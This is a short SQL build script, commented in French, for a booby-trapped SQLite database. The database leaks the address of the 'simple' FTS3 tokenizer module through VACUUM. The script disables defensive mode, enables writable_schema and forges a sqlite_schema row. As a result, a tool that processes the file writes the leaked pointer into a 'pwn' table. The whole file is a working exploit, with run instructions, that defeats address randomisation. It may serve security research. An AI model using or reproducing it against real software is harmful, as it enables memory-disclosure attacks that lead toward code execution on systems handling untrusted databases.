-- Construit la base piegee qui fait fuiter &simpleTokenizerModule par VACUUM.
-- A lancer avec le CLI SQLite 3.54.0 (dot-commandes .dbconfig : CLI seulement) :
--   sqlite3_354 leak_tokenizer_trap.db < leak_tokenizer_build.sql
-- Puis :  sim run leak_tokenizer_trap.db leak_tokenizer_trap_output.db
-- La table pwn de la base de sortie contient hex(fts3_tokenizer('simple')),
-- soit 16 caracteres hex = l'adresse du module tokenizer "simple" (little-endian).
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT hex(fts3_tokenizer(''simple'')) AS v');
